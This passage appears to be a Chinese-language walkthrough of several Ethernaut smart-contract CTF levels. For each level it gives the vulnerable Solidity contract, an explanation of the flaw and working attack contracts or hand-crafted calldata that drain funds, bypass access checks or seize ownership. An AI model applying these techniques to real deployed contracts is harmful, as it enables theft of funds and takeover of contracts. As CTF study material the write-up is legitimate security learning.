挺简单的, 只需要实现 INotifyable 接口, 然后在 amount 等于 10 的时候 revert NotEnoughBalance error, 这样 GoodSamaritan 就会再触发一次转账, 将钱包内所有的钱转走

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity >=0.8.0 <0.9.0;

import "https://github.com/OpenZeppelin/openzeppelin-contracts/blob/ecd2ca2cd7cac116f7a37d0e474bbb3d7d5e1c4d/contracts/utils/Address.sol";

// ...

contract Attack is INotifyable {
    error NotEnoughBalance();

    function request(address addr) external {
        GoodSamaritan gs = GoodSamaritan(addr);
        gs.requestDonation();
    }

    function notify(uint256 amount) pure external {
        if (amount == 10) {
            revert NotEnoughBalance();
        }
    }
}
```

## Gatekeeper Three

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract SimpleTrick {
    GatekeeperThree public target;
    address public trick;
    uint256 private password = block.timestamp;

    constructor(address payable _target) {
        target = GatekeeperThree(_target);
    }

    function checkPassword(uint256 _password) public returns (bool) {
        if (_password == password) {
            return true;
        }
        password = block.timestamp;
        return false;
    }

    function trickInit() public {
        trick = address(this);
    }

    function trickyTrick() public {
        if (address(this) == msg.sender && address(this) != trick) {
            target.getAllowance(password);
        }
    }
}

contract GatekeeperThree {
    address public owner;
    address public entrant;
    bool public allowEntrance;

    SimpleTrick public trick;

    function construct0r() public {
        owner = msg.sender;
    }

    modifier gateOne() {
        require(msg.sender == owner);
        require(tx.origin != owner);
        _;
    }

    modifier gateTwo() {
        require(allowEntrance == true);
        _;
    }

    modifier gateThree() {
        if (address(this).balance > 0.001 ether && payable(owner).send(0.001 ether) == false) {
            _;
        }
    }

    function getAllowance(uint256 _password) public {
        if (trick.checkPassword(_password)) {
            allowEntrance = true;
        }
    }

    function createTrick() public {
        trick = new SimpleTrick(payable(address(this)));
        trick.trickInit();
    }

    function enter() public gateOne gateTwo gateThree {
        entrant = tx.origin;
    }

    receive() external payable {}
}
```

条件: 调用 enter 函数

感觉没啥好说的? 只要 createTrick 和 getAllowance (trick.checkPassword) 在同一个交易中调用, 那么 block.timestamp 就是一致的

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// ...

contract Attack {
    GatekeeperThree keeper;

    constructor(address payable _keeper) {
        keeper = GatekeeperThree(_keeper);
    }

    function attack() external payable {
        require(msg.value > 0.001 ether);

        keeper.construct0r();
        keeper.createTrick();
        keeper.getAllowance(block.timestamp);

        payable(address(keeper)).transfer(msg.value);
        keeper.enter();
    }

    receive() external payable {
        revert();
    }
}
```

## Switch

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Switch {
    bool public switchOn; // switch is off
    bytes4 public offSelector = bytes4(keccak256("turnSwitchOff()"));

    modifier onlyThis() {
        require(msg.sender == address(this), "Only the contract can call this");
        _;
    }

    modifier onlyOff() {
        // we use a complex data type to put in memory
        bytes32[1] memory selector;
        // check that the calldata at position 68 (location of _data)
        assembly {
            calldatacopy(selector, 68, 4) // grab function selector from calldata
        }
        require(selector[0] == offSelector, "Can only call the turnOffSwitch function");
        _;
    }

    function flipSwitch(bytes memory _data) public onlyOff {
        (bool success,) = address(this).call(_data);
        require(success, "call failed :(");
    }

    function turnSwitchOn() public onlyThis {
        switchOn = true;
    }

    function turnSwitchOff() public onlyThis {
        switchOn = false;
    }
}
```

条件: flip the switch

<https://cylab.be/blog/334/solidity-abi-encoding-explained>

正常情况调用 flipSwitch 函数时, calldata 长这样

| length | desc |
| --- | --- |
| 4 bytes | selector of flipSwitch |
| 32 bytes | offset of the start of bytes |
| 32 bytes | length of bytes |
| 4 bytes | selector of bytes |

调用 turnSwitchOff 时的 calldata

```solidity
// invoke turnSwitchOff via flipSwitch
30c13ade
0000000000000000000000000000000000000000000000000000000000000020
0000000000000000000000000000000000000000000000000000000000000004
20606e1500000000000000000000000000000000000000000000000000000000 // selector of turnSwitchOff
```

calldatacopy 会从第 68 字节开始, 读取 4 字节的内容, 即上面的 0x20606e15 (selector of turnSwitchOff)

但实际上, calldata 内对于动态类型参数的确定是通过 offset 实现的, 这个 offset 可以任意指定, 只要能被 EVM 找到就行

即我们可以将 `_data` 参数的 offset 设置成一个比较远的值, 然后构造其它数据, 使其刚好符合 onlyOff modifier 的条件

```solidity
// invoke turnSwitchOn via flipSwitch
30c13ade
0000000000000000000000000000000000000000000000000000000000000060 // offset of bytes
0000000000000000000000000000000000000000000000000000000000000000 // nop
20606e1500000000000000000000000000000000000000000000000000000000 // nop, but starts with selector of turnSwitchOff
0000000000000000000000000000000000000000000000000000000000000004 // length of bytes
76227e1200000000000000000000000000000000000000000000000000000000 // selector of turnSwitchOn
```

Solution

```javascript
web3.eth.sendTransaction({from: player, to: instance, data: "30c13ade0000000000000000000000000000000000000000000000000000000000000060000000000000000000000000000000000000000000000000000000000000000020606e1500000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000476227e1200000000000000000000000000000000000000000000000000000000"});
```

## HigherOrder

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.6.12;

contract HigherOrder {
    address public commander;

    uint256 public treasury;

    function registerTreasury(uint8) public {
        assembly {
            sstore(treasury_slot, calldataload(4))
        }
    }

    function claimLeadership() public {
        if (treasury > 255) commander = msg.sender;
        else revert("Only members of the Higher Order can become Commander");
    }
}
```

条件: commander = msg.sender

先调用 calldataload 从 calldata 的指定 offset 开始往后读取 32 字节的数据, 然后调用 sstore 将这 32 字节的数据保存至 treasury 所对应的 slot, 即改变 treasury 的值

函数签名限制类型为 uint8 没啥用, 手动构造 calldata 就行

Solution

```javascript
// change treasury
await web3.eth.sendTransaction({from: player, to: instance, data: '211c85ab0000000000000000000000000000000000000000000000000000000000000fff'});

// check treasury
(await contract.treasury()).toString();

// claim commander
await contract.claimLeadership();

// check commander
await contract.commander();
```

## Stake

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract Stake {

    uint256 public totalStaked;
    mapping(address => uint256) public UserStake;
    mapping(address => bool) public Stakers;
    address public WETH;

    constructor(address _weth) payable{
        totalStaked += msg.value;
        WETH = _weth;
    }

    function StakeETH() public payable {
        require(msg.value > 0.001 ether, "Don't be cheap");
        totalStaked += msg.value;
        UserStake[msg.sender] += msg.value;
        Stakers[msg.sender] = true;
    }
    function StakeWETH(uint256 amount) public returns (bool){
        require(amount >  0.001 ether, "Don't be cheap");
        (,bytes memory allowance) = WETH.call(abi.encodeWithSelector(0xdd62ed3e, msg.sender,address(this)));
        require(bytesToUint(allowance) >= amount,"How am I moving the funds honey?");
        totalStaked += amount;
        UserStake[msg.sender] += amount;
        (bool transfered, ) = WETH.call(abi.encodeWithSelector(0x23b872dd, msg.sender,address(this),amount));
        Stakers[msg.sender] = true;
        return transfered;
    }

    function Unstake(uint256 amount) public returns (bool){
        require(UserStake[msg.sender] >= amount,"Don't be greedy");
        UserStake[msg.sender] -= amount;
        totalStaked -= amount;
        (bool success, ) = payable(msg.sender).call{value : amount}("");
        return success;
    }
    function bytesToUint(bytes memory data) internal pure returns (uint256) {
        require(data.length >= 32, "Data length must be at least 32 bytes");
        uint256 result;
        assembly {
            result := mload(add(data, 0x20))
        }
        return result;
    }
}
```

条件:

1. Stake 合约的余额 > 0
2. totalStaked > Stake 合约的余额
3. `Stakers[msg.sender] = true`
4. `UserStake[msg.sender] = 0`

StakeWETH 内部的两次 call 调用分别对应 ERC-20 标准的 allowance 和 transferFrom

这里的问题在于 call 之后并没有验证是否调用成功, 导致可以无需任何 WETH 消耗即可凭空增加 totalStaked, 最终使得 totalStaked 和 balance 不相等, 再通过 selfdestruct 强制向合约转入 ETH, 即可满足前两个条件

然后 Unstake 内部在转出 ETH 之后并没有更改 Stakers 数组里的内容, 使得用户可以先 StakeETH 然后 Unstake, 虽然质押的余额为 0, 但仍然属于 staker, 即满足了后两个条件

Solution

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/interfaces/IERC20.sol";

// ...

contract Attack {
    Stake stake;
    IERC20 weth;

    constructor(address _stake, address _weth) {
        stake = Stake(_stake);
        weth = IERC20(_weth);
    }

    function fakeStake() external payable {
        require(msg.value == 0.001 ether);
        weth.approve(address(stake), 0.002 ether);
        stake.StakeWETH(0.002 ether);
        selfdestruct(payable(address(stake)));
    }
}
```

```javascript
// invoke Attack.fakeStake()

// check balance
await getBalance(instance); // 0.001 eth
// check totalStaked
fromWei((await contract.totalStaked()).toString()); // 0.002 eth

await contract.StakeETH({value: toWei("0.0011")});
await contract.Unstake(toWei("0.0011"));

// check user
await contract.Stakers(player); // true
(await contract.UserStake(player)).toString(); // 0
```

<https://app.blocksec.com/explorer/tx/sepolia/0x39d8054fd72117f8f1969fc13757f79113dd039b55e2ab8ebf71ebcfa902f143>
